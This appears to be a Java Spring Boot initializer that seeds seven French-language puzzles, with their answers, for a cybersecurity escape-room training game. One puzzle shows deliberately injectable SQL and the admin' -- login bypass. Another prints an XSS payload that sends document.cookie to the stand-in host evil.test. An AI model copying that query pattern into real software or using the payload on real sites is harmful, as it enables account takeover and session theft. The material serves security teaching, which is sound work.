package com.cyberescape.config;

import com.cyberescape.entity.Puzzle;
import com.cyberescape.entity.enums.PuzzleType;
import com.cyberescape.repository.PuzzleRepository;
import com.cyberescape.util.CaesarCipher;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.Base64;
import java.util.HexFormat;
import lombok.RequiredArgsConstructor;
import lombok.extern.slf4j.Slf4j;
import org.springframework.boot.ApplicationArguments;
import org.springframework.boot.ApplicationRunner;
import org.springframework.stereotype.Component;

/** Insère les trois énigmes au démarrage si elles n'existent pas. Les solutions restent côté serveur. */
@Slf4j
@Component
@RequiredArgsConstructor
public class DataInitializer implements ApplicationRunner {

    static final String CAESAR_PLAINTEXT = "LE PIRATE EST DANS LE RESEAU";
    static final int CAESAR_SHIFT = 3;

    private final PuzzleRepository puzzleRepository;

    @Override
    public void run(ApplicationArguments args) {
        createIfMissing(1, PuzzleType.SQL_INJECTION,
                "Niveau 1 - Web Security : la porte dérobée",
                "Un attaquant s'est connecté en tant qu'administrateur en saisissant admin' -- comme identifiant. "
                        + "Analysez l'extrait de code ci-dessous. Nommez la vulnérabilité exploitée et indiquez "
                        + "la correction sécurisée à appliquer.",
                """
                String username = request.getParameter("username");
                String password = request.getParameter("password");
                String query = "SELECT * FROM users WHERE username = '" + username
                        + "' AND password = '" + password + "'";
                Statement stmt = connection.createStatement();
                ResultSet rs = stmt.executeQuery(query);
                """,
                "SQL injection + requêtes paramétrées (PreparedStatement)",
                "Regardez comment les entrées de l'utilisateur sont assemblées dans la requête.",
                "Le nom de la faille commence par SQL. La correction utilise des requêtes paramétrées.");

        createIfMissing(2, PuzzleType.CAESAR_CIPHER,
                "Niveau 2 - Cryptographie : le message intercepté",
                "Un message chiffré avec le chiffrement de César a été intercepté sur le réseau interne. "
                        + "Déchiffrez-le et saisissez le message en clair.",
                "Message intercepté : " + CaesarCipher.encrypt(CAESAR_PLAINTEXT, CAESAR_SHIFT),
                CAESAR_PLAINTEXT,
                "Chaque lettre a été décalée d'un nombre fixe de positions dans l'alphabet.",
                "Le décalage est de " + CAESAR_SHIFT + " positions.");

        createIfMissing(3, PuzzleType.DIGITAL_FORENSICS,
                "Niveau 3 - Forensique : le compte compromis",
                "Analysez ces extraits de logs d'authentification. Un seul compte a été compromis. "
                        + "Saisissez son identifiant.",
                """
                2025-11-28 02:14:03 AUTH FAIL user=j.dupont ip=10.0.0.12
                2025-11-28 02:14:09 AUTH OK   user=j.dupont ip=10.0.0.12
                2025-11-28 03:41:10 AUTH FAIL user=m.karim ip=185.220.101.7
                2025-11-28 03:41:12 AUTH FAIL user=m.karim ip=185.220.101.7
                2025-11-28 03:41:15 AUTH FAIL user=m.karim ip=185.220.101.7
                2025-11-28 03:41:19 AUTH FAIL user=m.karim ip=185.220.101.7
                2025-11-28 03:41:25 AUTH OK   user=m.karim ip=185.220.101.7
                2025-11-28 03:42:02 PRIV user=m.karim action=sudo role=admin
                2025-11-28 03:44:31 FILE user=m.karim action=download file=customers.db size=412MB
                2025-11-28 08:05:12 AUTH OK   user=s.benali ip=10.0.0.25
                2025-11-28 08:30:44 AUTH FAIL user=s.benali ip=10.0.0.25
                2025-11-28 08:30:50 AUTH OK   user=s.benali ip=10.0.0.25
                """,
                "m.karim",
                "Cherchez une série d'échecs suivie d'une réussite depuis une adresse IP externe.",
                "Le compte compromis a ensuite élevé ses privilèges et téléchargé un fichier sensible.");

        createIfMissing(4, PuzzleType.XSS_ANALYSIS,
                "Niveau 4 - Web Security : script caché (XSS)",
                "Un commentaire malveillant s'exécute dans le navigateur de chaque visiteur. "
                        + "Identifiez la vulnérabilité exacte et la protection à appliquer lors du rendu HTML.",
                """
                // Rendu d'un commentaire utilisateur dans une page HTML :
                <div class="comment">
                  ${userComment}
                </div>
                // Entrée soumise : <script>fetch('https://evil.test/?c='+document.cookie)</script>
                """,
                "XSS + échappement HTML (escape)",
                "Le code injecté est exécuté côté client dans le navigateur (Cross-Site Scripting).",
                "Nommez la faille (XSS) et indiquez qu'il faut échapper (escape) les caractères HTML.");

        String base64Secret = "cyber-secret-2025";
        createIfMissing(5, PuzzleType.ENCODING_DECODE,
                "Niveau 5 - Encodage : charge utile obfusquée",
                "Une chaîne encodée a été interceptée dans les logs du proxy. "
                        + "Décodez-la pour retrouver le secret caché.",
                Base64.getEncoder().encodeToString(base64Secret.getBytes(StandardCharsets.UTF_8)),
                base64Secret,
                "Le signe '=' à la fin est caractéristique d'un encodage Base64.",
                "Utilisez un décodeur Base64 (ex. base64 -d ou atob).");

        String md5Plaintext = "password";
        createIfMissing(6, PuzzleType.HASH_CRACKING,
                "Niveau 6 - Cryptographie : empreinte MD5",
                "Une base de données compromise contenait des mots de passe hachés en MD5 sans sel. "
                        + "Retrouvez le mot de passe en clair correspondant à cette empreinte.",
                "MD5 : " + md5Hex(md5Plaintext),
                md5Plaintext,
                "MD5 sans sel est vulnérable aux dictionnaires et tables arc-en-ciel.",
                "C'est le mot de passe anglais le plus célèbre et le plus faible.");

        createIfMissing(7, PuzzleType.PHISHING_ANALYSIS,
                "Niveau 7 - Ingénierie sociale : en-têtes d'e-mail",
                "Un collaborateur a reçu un e-mail urgent se faisant passer pour support@banque-securite.fr. "
                        + "Analysez les en-têtes SMTP et saisissez le domaine réel de l'expéditeur.",
                """
                From: "Support Sécurité" <support@banque-securite.fr>
                Reply-To: urgent@verify-account-login.ru
                Return-Path: <bounce@verify-account-login.ru>
                Received: from mail.verify-account-login.ru (194.87.12.44)
                Authentication-Results: spf=fail smtp.mailfrom=verify-account-login.ru; dkim=none
                """,
                "verify-account-login.ru",
                "L'en-tête From peut être usurpé : vérifiez Return-Path, Reply-To et Authentication-Results.",
                "Le domaine frauduleux se termine par .ru.");
    }

    private static String md5Hex(String value) {
        try {
            byte[] digest = MessageDigest.getInstance("MD5").digest(value.getBytes(StandardCharsets.UTF_8));
            return HexFormat.of().formatHex(digest);
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException("MD5 indisponible", e);
        }
    }

    private void createIfMissing(int level, PuzzleType type, String title, String description,
                                 String content, String solution, String... hints) {
        if (puzzleRepository.existsByLevel(level)) {
            return;
        }
        Puzzle p = new Puzzle();
        p.setLevel(level);
        p.setType(type);
        p.setTitle(title);
        p.setDescription(description);
        p.setContent(content.stripTrailing());
        p.setSolution(solution);
        p.setHints(String.join(Puzzle.HINT_SEPARATOR, hints));
        puzzleRepository.save(p);
        log.info("Énigme niveau {} initialisée", level);
    }
}
